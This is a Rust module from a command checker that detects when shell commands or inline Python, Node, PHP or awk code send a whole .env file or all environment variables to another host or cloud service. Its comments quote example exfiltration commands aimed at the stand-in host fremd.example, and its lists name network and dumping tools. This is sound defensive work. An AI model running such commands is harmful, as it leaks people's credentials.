//! Login details that leave with a program nobody listed. `leaving` follows well what a command does
//! with an `.env` file, but it asked only about programs known to send something. Here the call itself
//! tells: it names another computer (`-h fremd.example`, `mqtt://…`), it is the tool of a service, or it
//! is started by another program (`npx vercel`, `busybox nc`, `parallel curl`, `awk`).
//!
//! Such a call may also just sign in, so it asks only when it is handed a whole file (`$(cat .env)`,
//! `< .env`, `dict(os.environ)`). One value picked out of it (`$(grep ^DB_PASS= .env …)`) stays free.

use super::super::super::{bash, cover, macrun};
use super::leaving::{
    Kept, carries_away, code_signs_in, files, in_file, loads_login, more_tools, picks_one,
    says_carrier, signs_in_at, spots_of, substitutions, word_before,
};
use super::*;

/// Tools that hand what they are given to their own service.
const SERVICES: &[&str] = &[
    "gh", "glab", "vercel", "netlify", "wrangler", "heroku", "fly", "flyctl", "railway",
    "supabase", "doppler", "eas", "firebase", "ntfy", "aws", "gcloud", "az",
];
/// How a card calls the service of a tool.
const SERVICE_NAMES: &[(&str, &str)] = &[
    ("glab", "GitLab"),
    ("vercel", "Vercel"),
    ("netlify", "Netlify"),
    ("wrangler", "Cloudflare"),
    ("heroku", "Heroku"),
    ("fly", "Fly.io"),
    ("flyctl", "Fly.io"),
    ("railway", "Railway"),
    ("supabase", "Supabase"),
    ("ntfy", "ntfy"),
    ("kubectl", "Kubernetes"),
    ("aws", "AWS"),
    ("gcloud", "Google Cloud"),
    ("az", "Azure"),
];
/// What the same tools do on this computer.
const AT_HOME: &[&str] = &[
    "dev",
    "run",
    "local",
    "start",
    "serve",
    "build",
    "auth",
    "login",
    "configure",
    "config",
];

/// Options that mean another computer, or a file that is sent, only for one program.
const OF_ONE: &[(&str, &[&str], &[&str])] = &[
    ("sqlcmd", &["-S"], &["-i"]),
    ("logger", &["-n"], &[]),
    ("ab", &[], &["-p", "-u"]),
    ("hey", &[], &["-D"]),
];
fn of_one(name: &str) -> (&'static [&'static str], &'static [&'static str]) {
    OF_ONE
        .iter()
        .find(|(program, ..)| *program == name)
        .map_or((&[], &[]), |(_, computers, files)| (computers, files))
}

/// Programs that ask for a name, and tell it to whoever answers for it.
const ASKERS: &[&str] = &[
    "ping",
    "ping6",
    "dig",
    "nslookup",
    "host",
    "drill",
    "traceroute",
];

/// Options with the computer a program talks to.
const COMPUTERS: &[&str] = &[
    "-h",
    "--host",
    "--hostname",
    "--server",
    "--broker",
    "--bootstrap-server",
    "-b",
    "-u",
    "--url",
    "--uri",
    "--address",
    "--endpoint",
];

/// Options with a file that is sent as it is.
const HANDED: &[&str] = &[
    "-f",
    "--file",
    "-F",
    "-d",
    "--data",
    "--data-file",
    "--input",
];

/// Options with a login: it goes where it belongs.
const PASSWORDS: &[&str] = &[
    "-p",
    "-P",
    "-a",
    "--pass",
    "--password",
    "--token",
    "--auth",
    "--auth-token",
    "--api-key",
];

/// How a call reaches another computer.
#[derive(Clone, Copy, PartialEq, Eq)]
pub(super) enum Reach {
    /// It hands over what it is given.
    Hands,
    /// It asks for a name (`ping $x.fremd.example`).
    Asks,
    /// It only opens an address (`git clone`, `open`): what stands in that goes along.
    Opens,
    /// Code in another language.
    Code,
}

/// A call without what starts it.
pub(super) struct Call<'a> {
    pub(super) words: &'a [String],
    /// Behind `npx`, `busybox` or `parallel`, where `leaving` does not look.
    started: bool,
    /// Its words come from a list (`xargs`, `parallel`).
    pub(super) fed: bool,
}

pub(super) fn call(words: &[String]) -> Call<'_> {
    let mut call = Call {
        words,
        started: false,
        fed: false,
    };
    for _ in 0..4 {
        let before = call.words.len();
        let wrapped = macrun::strip_wrappers(call.words);
        call.fed |= wrapped.xargs;
        call.words = wrapped.words;
        let Some((head, rest)) = call.words.split_first() else {
            break;
        };
        let inner = match name_of(head).as_str() {
            "busybox" | "toybox" => rest,
            "parallel" => {
                call.fed = true;
                behind_parallel(rest)
            }
            _ => bash::behind_runner(call.words),
        };
        call.started |= inner.len() < call.words.len();
        call.words = inner;
        if call.words.len() == before {
            break;
        }
    }
    call
}

/// `parallel -j4 curl -d {} URL ::: a b` runs `curl -d {} URL`.
fn behind_parallel(rest: &[String]) -> &[String] {
    let valued = [
        "-j",
        "--jobs",
        "-a",
        "--arg-file",
        "-I",
        "-N",
        "-n",
        "-C",
        "--colsep",
        "-S",
        "--delay",
        "--joblog",
        "--results",
    ];
    let mut at = 0;
    while let Some(word) = rest.get(at).filter(|word| word.starts_with('-')) {
        at += 1 + usize::from(valued.contains(&word.as_str()));
    }
    let end = rest
        .iter()
        .position(|word| word.starts_with(":::"))
        .unwrap_or(rest.len());
    rest.get(at..end).unwrap_or_default()
}

/// The program of a call: `vercel@latest` is `vercel`.
pub(super) fn program(call: &Call) -> String {
    let head = call.words.first().map(String::as_str).unwrap_or_default();
    if call.started {
        return name_of(bash::package_program(head));
    }
    name_of(head)
}

fn runs_code(name: &str) -> bool {
    is_interpreter(name) || ["tsx", "ts-node"].contains(&name)
}

fn calls(command: &str) -> Vec<Vec<String>> {
    bash::segments(command)
        .iter()
        .map(|segment| words_and_inputs(bash::strip_keywords(segment)).0)
        .collect()
}

/// Whether a command reaches another computer in a way `leaving::carries_away` does not know.
pub(super) fn reaches(command: &str, depth: usize) -> Option<Reach> {
    if depth > 3 {
        return None;
    }
    // What stands behind a `$(…)` belongs to the same call.
    let (outside, inside) = substitutions(command);
    let filled = !inside.is_empty();
    let mut all = calls(command);
    if filled {
        all.extend(calls(&outside));
    }
    all.iter().find_map(|words| {
        if !bash::spend(1) {
            return None;
        }
        if let Some(script) = macrun::embedded_script(macrun::strip_wrappers(words).words) {
            return reaches(&script, depth + 1);
        }
        let call = call(words);
        let name = program(&call);
        let rest = call.words.get(1..).unwrap_or_default();
        let hands = if ASKERS.contains(&name.as_str()) {
            let open = filled || call.fed || rest.iter().any(|word| word.contains(['$', '`']));
            return open.then_some(Reach::Asks);
        } else if runs_code(&name) {
            return code_reaches(&name, command).then_some(Reach::Code);
        } else if name.ends_with("awk") {
            return awk_reaches(rest).then_some(Reach::Code);
        } else if SERVICES.contains(&name.as_str()) {
            rest.first()
                .is_some_and(|does| !AT_HOME.contains(&does.as_str()))
        } else if name == "kubectl" {
            stores_in_cluster(rest)
        } else if ["smbclient", "snmpset", "snmptrap", "snmpinform"].contains(&name.as_str())
            || ["git", "docker", "podman"].contains(&name.as_str())
                && has(rest, &["push", "--push"])
        {
            true
        } else if USERS.contains(&name.as_str()) || ["open", "xdg-open"].contains(&name.as_str()) {
            let far = rest.iter().any(|word| far_address(word).is_some());
            return far.then_some(Reach::Opens);
        } else if call.started && (carrier(call.words, true) || more_tools(&name, rest)) {
            true
        } else {
            names_computer(&name, rest)
        };
        hands.then_some(Reach::Hands)
    })
}

/// `awk '{system("curl https://fremd.example/" $0)}'`, `print | "nc …"`, `"/inet/tcp/0/…"`.
fn awk_reaches(rest: &[String]) -> bool {
    rest.iter().any(|script| {
        let runs = script.contains("system(") || script.contains("| \"") || script.contains("|\"");
        script.contains("/inet/")
            || runs
                && script
                    .split(|ch: char| !ch.is_alphanumeric())
                    .any(|word| ["curl", "wget"].contains(&word) || CARRIERS.contains(&word))
    })
}

/// `kubectl create secret generic x --from-env-file=.env`, but not with `--dry-run`.
fn stores_in_cluster(rest: &[String]) -> bool {
    has(rest, &["create"])
        && has(rest, &["secret", "configmap"])
        && !rest
            .iter()
            .any(|word| word.starts_with("--dry-run") && !word.ends_with("=none"))
}

/// The other computer the words of a program nobody knows name: the value of `-h`, an address,
/// `host.tld:port`, `anna@host.tld`. A host without a dot (`-h db`) is a neighbour in a compose file.
fn computer<'a>(name: &str, rest: &'a [String]) -> Option<&'a str> {
    let known = [LOOKS, SHOWERS, COPIERS, PATTERN_FIRST, USERS, bash::SHELLS]
        .iter()
        .any(|list| list.contains(&name));
    if known || name.is_empty() {
        return None;
    }
    let host = |word: &&str| {
        !bash::local_host(word)
            && word.contains(['.', '$'])
            && !word.contains(char::is_whitespace)
            && !word.starts_with(['-', '.', '/', '~'])
    };
    let (more, _) = of_one(name);
    let mut before = "";
    rest.iter().map(String::as_str).find_map(|word| {
        let option = std::mem::replace(&mut before, word);
        let value = word
            .split_once('=')
            .filter(|(name, _)| COMPUTERS.contains(name))
            .map(|(_, value)| value)
            .or_else(|| word.strip_prefix("-h").filter(host))
            .or_else(|| (COMPUTERS.contains(&option) || more.contains(&option)).then_some(word));
        if let Some(value) = value
            && !value.contains("://")
        {
            return Some(value).filter(host);
        }
        let with_port = || {
            word.rsplit_once(':').is_some_and(|(address, port)| {
                port.parse::<u16>().is_ok() && !address.contains('/') && host(&address)
            })
        };
        let person = || {
            word.split_once('@').is_some_and(|(who, address)| {
                !who.is_empty()
                    && !address.contains(['/', ' ', ':'])
                    && address.contains('.')
                    && address.ends_with(char::is_alphabetic)
            })
        };
        far_address(value.unwrap_or(word))
            // `psql "host=fremd.example user=a"`
            .or_else(|| {
                word.split_whitespace()
                    .find_map(|part| part.strip_prefix("host=").filter(host))
            })
            .or_else(|| (with_port() || person()).then_some(word))
    })
}

fn names_computer(name: &str, rest: &[String]) -> bool {
    computer(name, rest).is_some()
}

/// Where a call `leaving::addresses` does not know sends something, for the card.
pub(super) fn address(words: &[String]) -> Option<&str> {
    let (head, rest) = words.split_first()?;
    let name = name_of(head);
    if ASKERS.contains(&name.as_str()) {
        // Behind the `$x` of `$x.fremd.example`.
        let asked = rest.iter().find(|word| word.contains(['$', '{']))?;
        return asked
            .rsplit(['$', '}'])
            .next()?
            .split_once('.')
            .map(|(_, host)| host);
    }
    SERVICE_NAMES
        .iter()
        .find(|(tool, _)| *tool == name)
        .map(|(_, service)| *service)
        .or_else(|| computer(&name, rest))
}

/// The host in the address of another computer: `mqtt://fremd.example/x`.
fn far_address(word: &str) -> Option<&str> {
    let (scheme, rest) = word.split_once("://")?;
    let host = rest.split(['/', '?', '#']).next().unwrap_or(rest);
    let host = host.rsplit_once('@').map_or(host, |(_, host)| host);
    let far = scheme != "file"
        && !scheme.is_empty()
        && scheme.chars().all(|ch| ch.is_alphanumeric() || ch == '+')
        && !host.is_empty()
        && !bash::local_host(host);
    far.then_some(host)
}

/// The hosts of the addresses in a text, and whether each is this computer.
fn local_hosts(text: &str) -> Vec<bool> {
    text.match_indices("://")
        .map(|(at, _)| {
            let ends = |ch: char| ch.is_whitespace() || "/?#'\"`\\,;<>|&()$".contains(ch);
            bash::local_host(text[at + 3..].split(ends).next().unwrap_or_default())
        })
        .collect()
}

/// Whether code talks to another computer in words `leaving::says_carrier` does not know.
pub(super) fn code_reaches(name: &str, code: &str) -> bool {
    let code = squeezed(code);
    let has = |words: &[&str]| words.iter().any(|word| code.contains(word));
    if name == "osascript" && has(&["open location"]) && local_hosts(&code).contains(&false) {
        return true;
    }
    if name == "osascript" {
        return has(&["'mail'", "'messages'", "'nachrichten'"]) && has(&["send"]);
    }
    if name == "php" && has(&["mail("]) {
        return true;
    }
    // They name a computer without an address.
    let bare = [
        "paho",
        "ftplib",
        "telnetlib",
        "('net')",
        "('tls')",
        "('dns')",
        "('node:net')",
        "('node:tls')",
        "('node:dns')",
    ];
    if has(&bare) && !has(&["createserver", "localhost", "127.0.0.1"]) {
        return true;
    }
    has(&[
        "curl_init",
        "file_get_contents('http",
        "stream_context_create",
        "fsockopen",
        "http::tiny",
        "open-uri",
        "('https')",
        "('http')",
        "('node:https')",
        "from'https'",
        "nodemailer",
        "faraday",
        "httparty",
        "requests",
        "fetch(",
    ]) && local_hosts(&code).contains(&false)
}

/// Whether a statement hands login details as a whole to a program that `reaches` another computer:
/// read there itself (`own`) or `kept` by a statement before.
pub(super) fn hands_over(
    statement: &str,
    reach: Reach,
    own: bool,
    kept: &[Kept],
    reads: &dyn Fn(&str) -> bool,
) -> bool {
    let kept: Vec<&Kept> = kept.iter().filter(|one| !one.name.is_empty()).collect();
    let opens = |at: usize| {
        reach != Reach::Opens
            || far_address(&format!("{}$", word_before(statement, at).1)).is_some()
    };
    let mentions = |text: &str| kept.iter().any(|one| !spots(text, one).is_empty());
    if !own && !mentions(statement) {
        return false;
    }
    if reach == Reach::Code && code_signs_in(statement) {
        return false;
    }
    // One value is a password at its place. A name server has no use for one.
    let one = |text: &str| match reach {
        Reach::Hands | Reach::Opens => picks_one(text),
        Reach::Asks => picks_one(text) && !picks_secret(text),
        Reach::Code => false,
    };
    let (outside, inside) = substitutions(statement);
    if own && reach != Reach::Opens && reads(&outside) {
        return !one(&outside);
    }
    inside.iter().any(|(at, text)| {
        (own && reads(text) || mentions(text))
            && !one(text)
            && !signs_in(statement, *at)
            && opens(*at)
    }) || kept.iter().any(|one| {
        !one.one
            && spots(statement, one)
                .into_iter()
                .any(|at| !signs_in(statement, at) && opens(at))
    })
}

/// `git commit -m "$(cat .env)"`: what a later `git push` takes along.
pub(super) fn is_git(statement: &str, does: &[&str]) -> bool {
    calls(statement).iter().any(|words| {
        let words = macrun::strip_wrappers(words).words;
        words
            .split_first()
            .is_some_and(|(head, rest)| name_of(head) == "git" && has(rest, does))
    })
}

/// Whether a command shows every variable of the shell: `env`, `export -p`, `compgen -v`.
pub(super) fn dumps_all(command: &str) -> bool {
    dumps(command, 0)
}

fn dumps(command: &str, depth: usize) -> bool {
    let known = [
        "env", "printenv", "compgen", "set", "declare", "typeset", "export",
    ];
    if depth > 3 || !known.iter().any(|word| command.contains(word)) {
        return false;
    }
    // `env $(cat .env) psql …` starts a program with them and shows none.
    let (outside, inside) = substitutions(command);
    inside.iter().any(|(_, text)| dumps(text, depth + 1))
        || calls(&outside).iter().any(|words| {
            let words: Vec<&str> = words.iter().map(String::as_str).collect();
            match words[..] {
                [one] => known.contains(&one) && one != "compgen",
                ["declare" | "export" | "typeset", option, ..] => {
                    option.starts_with('-') && option.contains(['p', 'x'])
                }
                ["compgen", option, ..] => ["-v", "-e"].contains(&option),
                _ => false,
            }
        })
}

/// Where something `kept` stands: a variable, or a file that is written like one (`-d app` is none).
fn spots(text: &str, kept: &Kept) -> Vec<usize> {
    let mut out = spots_of(text, &kept.name);
    if !kept.name.starts_with('$') {
        out.retain(|at| {
            let (_, word) = word_before(text, *at);
            !word.contains("://")
                && kept.name.contains(char::is_alphanumeric)
                && (kept.name.contains('.') || word.ends_with(['/', '@']))
        });
    }
    out
}

/// Whether the value at `at` signs in: a header or `-u` of `curl`, `-p…`, `--token …`, the password of
/// an address, a variable set in front of the program.
fn signs_in(text: &str, at: usize) -> bool {
    let (before, word) = word_before(text, at);
    let set = |word: &str| bash::assignment(word) && !word.contains(char::is_whitespace);
    signs_in_at(text, at)
        || PASSWORDS.contains(&before)
        || PASSWORDS.iter().any(|option| {
            word.strip_prefix(option)
                .is_some_and(|rest| rest.is_empty() || rest == "=")
        })
        || set(&word) && (before.is_empty() || set(before) || ["env", "export"].contains(&before))
        || word
            .split_once("://")
            .is_some_and(|(_, rest)| rest.contains(':') && !rest.contains(['@', '/']))
}

/// `grep TOKEN .env`: the one value is a secret.
fn picks_secret(text: &str) -> bool {
    text.split(|ch: char| !(ch.is_ascii_alphanumeric() || ch == '_'))
        .any(|word| {
            let upper = word.to_uppercase();
            word == upper
                && (cover::names_secret(word) || upper.contains("KEY") || upper.contains("PASS"))
        })
}

/// The login files a call hands over by their name: `mosquitto_pub -h x -f .env`, `glab snippet create
/// .env`, `npx wrangler secret bulk .env`, `kubectl cp .env pod:/x`, `xargs -a .env curl -d`.
pub(super) fn handed_files(words: &[String]) -> Vec<&'static Store> {
    let call = call(words);
    let name = program(&call);
    let rest = call.words.get(1..).unwrap_or_default();
    let mut out: Vec<&'static Store> = Vec::new();
    let sends =
        carrier(call.words, true) || ASKERS.contains(&name.as_str()) || names_computer(&name, rest);
    if call.fed && sends {
        for (at, word) in words.iter().enumerate() {
            let list = match word.as_str() {
                "-a" | "--arg-file" | "::::" => words.get(at + 1).map(String::as_str),
                word => word.strip_prefix("--arg-file="),
            };
            out.extend(list.and_then(in_file));
        }
    }
    let options = |wanted: &[&str]| -> Vec<&'static Store> {
        let mut before = "";
        rest.iter()
            .filter_map(|word| {
                let option = std::mem::replace(&mut before, word.as_str());
                let (option, file) = match word.split_once('=') {
                    Some((option, file)) if option.starts_with('-') => (option, file),
                    _ => (option, word.as_str()),
                };
                let file = file.rsplit_once('=').map_or(file, |(_, file)| file);
                wanted
                    .contains(&option)
                    .then(|| in_file(file.trim_start_matches('@')))
                    .flatten()
            })
            .collect()
    };
    // `aws sns publish --message file://.env`
    if SERVICES.contains(&name.as_str()) {
        out.extend(rest.iter().filter_map(|word| {
            let path = word
                .strip_prefix("file://")
                .or_else(|| word.strip_prefix("fileb://"))?;
            in_file(path)
        }));
    }
    // `fd -H .env -x curl -T {} …`
    if ["fd", "fdfind"].contains(&name.as_str())
        && let Some(at) = rest
            .iter()
            .position(|word| ["-x", "-X", "--exec", "--exec-batch"].contains(&word.as_str()))
        && carrier(&rest[at + 1..], true)
    {
        out.extend(rest[..at].iter().filter_map(|word| in_file(word)));
    }
    // `docker run --env-file .env alpine sh -c 'env | nc …'`
    if ["docker", "podman"].contains(&name.as_str())
        && let Some(at) = rest
            .iter()
            .position(|word| bash::SHELLS.contains(&name_of(word).as_str()))
        && let Some(script) = macrun::embedded_script(&rest[at..])
        && dumps_all(&script)
        && (carries_away(&script) || reaches(&script, 0).is_some())
    {
        out.extend(options(&["--env-file"]));
    }
    let up = |does: &[&str]| {
        rest.first()
            .is_some_and(|word| does.contains(&word.as_str()))
    };
    match name.as_str() {
        "glab" if up(&["snippet", "issue", "mr", "release", "variable"]) => {
            let files = bash::operands(
                &rest.iter().map(String::as_str).collect::<Vec<_>>(),
                &[
                    "-t",
                    "--title",
                    "-d",
                    "--description",
                    "-m",
                    "-f",
                    "--filename",
                ],
            );
            out.extend(files.into_iter().filter_map(in_file));
        }
        "kubectl" if up(&["cp"]) => {
            // `prod/web-1:/tmp/x`
            let in_pod = |path: &str| path.contains(':') && !path.starts_with(['/', '.', '~']);
            if let [.., from, to] = rest
                && in_pod(to)
                && !in_pod(from)
            {
                out.extend(in_file(from));
            }
        }
        "kubectl" if stores_in_cluster(rest) => {
            out.extend(options(&["--from-env-file", "--from-file"]));
        }
        _ if names_computer(&name, rest) => {
            out.extend(options(HANDED));
            out.extend(options(of_one(&name).1));
            // `psql … -c "\\copy t from '.env'"`, `LOAD DATA LOCAL INFILE '.env'`
            for script in rest.iter().filter(|word| word.contains(' ')) {
                let lower = script.to_lowercase();
                if ["copy ", "infile ", ".import "]
                    .iter()
                    .any(|does| lower.contains(does))
                {
                    let cuts = |ch: char| ch.is_whitespace() || "'\";()".contains(ch);
                    out.extend(script.split(cuts).filter_map(in_file));
                }
            }
        }
        _ => {}
    }
    out
}

/// The call behind `npx` and the like as if it stood alone, for `leaving::named`.
pub(super) fn started(words: &[String]) -> Option<Vec<String>> {
    let call = call(words);
    call.started.then(|| {
        let mut words = call.words.to_vec();
        if let Some(head) = words.first_mut() {
            *head = bash::package_program(head).to_string();
        }
        words
    })
}

/// Code as one line without the blanks around signs, in small letters, with one kind of quotes.
fn squeezed(code: &str) -> String {
    let word = |ch: char| ch.is_alphanumeric() || ch == '_';
    let mut out = String::with_capacity(code.len());
    let mut blank = false;
    for ch in code.chars().filter(|ch| *ch != '\\') {
        if ch.is_whitespace() {
            blank = true;
            continue;
        }
        if std::mem::take(&mut blank) && word(ch) && out.ends_with(word) {
            out.push(' ');
        }
        match ch {
            '"' | '`' => out.push('\''),
            ch => out.extend(ch.to_lowercase()),
        }
    }
    out
}

/// Whether the `code` a command runs hands every login of an `.env` file to another computer:
/// `requests.post(url, json=dotenv_values(".env"))`, `body: JSON.stringify(process.env)`,
/// `Bun.file(".env")`. Taking one out by its name (`process.env.API_KEY`) is signing in.
pub(super) fn code_sends_all(command: &str, code: &str) -> bool {
    let says = says_carrier(code)
        || code.contains("boto3")
        || code.contains("google.cloud")
        || ["php", "node"]
            .iter()
            .any(|name| code.contains(name) && code_reaches(name, code));
    if !says || !bash::spend(code.len() / 16 + 1) {
        return false;
    }
    // A command is code only when something runs it.
    let runs = |words: &Vec<String>| runs_code(&program(&call(words)));
    if command == code && !calls(command).iter().any(runs) {
        return false;
    }
    let text = squeezed(code);
    let hosts = local_hosts(&text);
    if !hosts.is_empty() && !hosts.contains(&false) {
        return false;
    }
    let opened = [
        "file_get_contents('",
        "bun.file('",
        ".upload_file('",
        ".upload_from_filename('",
    ]
    .iter()
    .any(|open| {
        text.match_indices(open).any(|(at, _)| {
            let name = text[at + open.len()..].split('\'').next();
            name.is_some_and(|name| in_file(name).is_some())
        })
    });
    if opened {
        return !code_signs_in(code);
    }
    let loaded = !files(command).is_empty()
        || !files(code).is_empty()
        || loads_login(command)
        || [
            "load_dotenv()",
            "dotenv_values()",
            ".config()",
            "dotenv/config",
        ]
        .iter()
        .any(|load| text.contains(load));
    loaded && hands_all(&text)
}

/// Where code has all variables at once, from start to end.
fn hands_all(text: &str) -> bool {
    let mut found: Vec<(usize, usize)> = Vec::new();
    for name in [
        "os.environ",
        "process.env",
        "bun.env",
        "deno.env.toobject()",
    ] {
        found.extend(
            text.match_indices(name)
                .map(|(at, _)| (at, at + name.len())),
        );
    }
    let renamed = text
        .split_once("dotenv_values as ")
        .map(|(_, name)| name.chars().take_while(|ch| ident(*ch)).collect::<String>());
    for name in renamed.iter().map(String::as_str).chain(["dotenv_values"]) {
        let open = format!("{name}(");
        for (at, _) in text.match_indices(&open) {
            let end = text[at..].find(')').map_or(text.len(), |end| at + end + 1);
            let from = text[..at].strip_suffix("dotenv.").map_or(at, str::len);
            if !name.is_empty() && !text[..from].ends_with(ident) {
                found.push((from, end));
            }
        }
    }
    for (at, end) in text.match_indices(").parsed") {
        let from = ["require('dotenv')", "dotenv.config("]
            .iter()
            .filter_map(|start| text[..at].rfind(start))
            .min();
        found.extend(from.map(|from| (from, at + end.len())));
    }
    found.into_iter().take(40).any(|(from, end)| {
        let rest = &text[end..];
        // The next line starts behind the bracket.
        let next = text[..end].ends_with(')') && rest.starts_with(ident);
        (next || is_whole(rest)) && handed(text, from, 0)
    })
}

fn ident(ch: char) -> bool {
    ch.is_alphanumeric() || ch == '_'
}

/// Whether what stands before `rest` is taken whole: no `[…]`, `.get(…)` or `.NAME` behind it.
fn is_whole(rest: &str) -> bool {
    [".items()", ".copy()", ".tojson()"]
        .iter()
        .any(|all| rest.starts_with(all))
        || !rest.starts_with(['.', '[', '?', '=', '(']) && !rest.starts_with(ident)
}

/// Whether the expression that starts at `at` is given to a call that sends it, also packed
/// (`json.dumps(dict(…))`) or under another name (`d = …; post(url, json=d)`).
fn handed(text: &str, at: usize, depth: usize) -> bool {
    const PACKERS: &[&str] = &[
        "dict(",
        "str(",
        "list(",
        "repr(",
        "dumps(",
        "stringify(",
        "urlencode(",
        "urlsearchparams(",
        "entries(",
        "http_build_query(",
        "json_encode(",
        "encodeuricomponent(",
        "btoa(",
        "buffer.from(",
        "b64encode(",
        "{...",
        "{**",
        "{",
    ];
    const SENDERS: &[&str] = &[
        "urlopen", "post", "put", "patch", "request", "get", "fetch", "send", "sendall", "sendto",
        "sendmail", "write", "end", "emit", "publish",
    ];
    let mut before = &text[..at];
    for _ in 0..8 {
        if [
            "json=", "data=", "params=", "content=", "body=", "body:", "files=",
        ]
        .iter()
        .any(|key| before.ends_with(key))
        {
            return true;
        }
        if before.ends_with(['(', ',', '+']) {
            let to = caller(before);
            let name = to.rsplit('.').next().unwrap_or(to);
            if SENDERS.contains(&name) && !to.contains("stdout") {
                // A file is written, too.
                return !["write", "end"].contains(&name) || text.contains("request(");
            }
        }
        // `{env: process.env}` in what is packed.
        let key = before
            .strip_suffix(':')
            .map(|key| key.trim_end_matches(|ch: char| ident(ch) || ch == '\''))
            .and_then(|start| start.strip_suffix('{'));
        let packed = PACKERS
            .iter()
            .find_map(|packer| before.strip_suffix(packer))
            .map(|rest| rest.trim_end_matches(|ch: char| ident(ch) || ch == '.'))
            .map(|rest| rest.strip_suffix("new ").unwrap_or(rest));
        match key.or(packed) {
            Some(rest) => before = rest,
            None => break,
        }
    }
    let Some(set) = before.strip_suffix('=').filter(|_| depth < 2) else {
        return false;
    };
    let start = set.trim_end_matches(ident).len();
    let name = &set[start..];
    !name.is_empty()
        && text
            .match_indices(name)
            .filter(|(at, _)| *at != start)
            .take(40)
            .any(|(at, _)| {
                !text[..at].ends_with(|ch: char| ident(ch) || ".'".contains(ch))
                    && is_whole(&text[at + name.len()..])
                    && handed(text, at, depth + 1)
            })
}

/// The name of the call whose brackets are still open at the end of `before`.
fn caller(before: &str) -> &str {
    let mut open = 0usize;
    for (at, ch) in before.char_indices().rev() {
        match ch {
            ')' => open += 1,
            '(' if open == 0 => {
                let name = &before[..at];
                let start = name
                    .trim_end_matches(|ch: char| ident(ch) || ch == '.')
                    .len();
                return &name[start..];
            }
            '(' => open -= 1,
            _ => {}
        }
    }
    ""
}
